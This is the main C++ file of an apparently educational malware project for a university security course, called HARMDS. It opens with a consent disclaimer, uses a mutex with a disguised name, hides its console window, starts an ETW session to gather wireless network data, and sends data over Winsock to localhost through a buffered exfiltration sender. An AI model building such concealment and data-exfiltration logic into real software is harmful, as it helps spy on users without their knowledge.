#include <Windows.h>
#include <thread>
#include <iostream>
#include "./defenseEvasion/evasion.h"
#include "./exfiltration/exfil.h"
#include "./exfiltration/buffered_sender.h"
#include "./exfiltration/winsockClient.h"
#include "./persistence/persist.h"
#include "./etw/session.h"

BOOL disclaimer() {
	int alert = MessageBox(NULL, L"This project was developed for the CYBER 344 BYU course and it is for educational use only. This project is not intended to be used for malicious purposes and the creators assumer no responsibilities for any damages or incidents that occur. By clicking 'yes' you agree with this statement and allow the program to run on this device. If 'no' is selected the program will terminate.", L"DISCLAIMER", MB_YESNO | MB_ICONWARNING | MB_TOPMOST);
	if (alert == IDNO) {
		MessageBox(NULL, L"Understood. The request will be honored.", L"HARMDS TERMINATE", MB_OK);
		return FALSE;
	}
	return TRUE;
}

int main() {
	// Sets a mutex so only one instance of HARMDS can run on a system
	HANDLE hMutex = CreateMutexW(NULL, FALSE, L"Global\\LANMAN_ETW_Tracer");
	DWORD mutexError = GetLastError();

	if (hMutex == NULL) {
		return 1;
	}
	if (GetLastError() == ERROR_ALREADY_EXISTS) {
		CloseHandle(hMutex);
		return 0;
	}

	// Backgrounds the terminal screen so it is less visible to a user
	FreeConsole(); 

	// Shows disclaimer and user chooses to agree or not
	BOOL result = 0;
	std::thread disclaim([&result]{ result = disclaimer(); });
	disclaim.join();
	if (result == FALSE) {
		return 0;
	}

	// Startup sequence

	// Sets EventViewer's config

	// Waits till event viewer is full

	// ETW time - grabs information about connected wireless networks
	std::thread etwThread;
	etwThread = std::thread(StartEtwSession);

	// text. ToDo: Figure out the order of events

	// Exfil
	// 
	// Winsock
	if (!InitializeWinsockClient("127.0.0.1", 9000)) {
		return 1;
	}

	// 2. Create BufferedSender (bytes, timeout_in_ms)
	BufferedSender sender(64, 3000);
	sender.StartAutoFlush(100); // Checks timeout every 100 ms, sends when timeout

	// 3. Add character or string
	sender.AddDataToSend("");

	// 4. Clean up and shutdown
	sender.StopAutoFlush();
	sender.FlushRemaining();
	CloseWinsockClient();

	// Shutdown sequence
	if (etwThread.joinable()) { etwThread.join(); } // Add one of these for each thread you make if you do not call join before the shutdown sequence.
	StopEtwSession();
	CloseHandle(hMutex);
	return 0;
}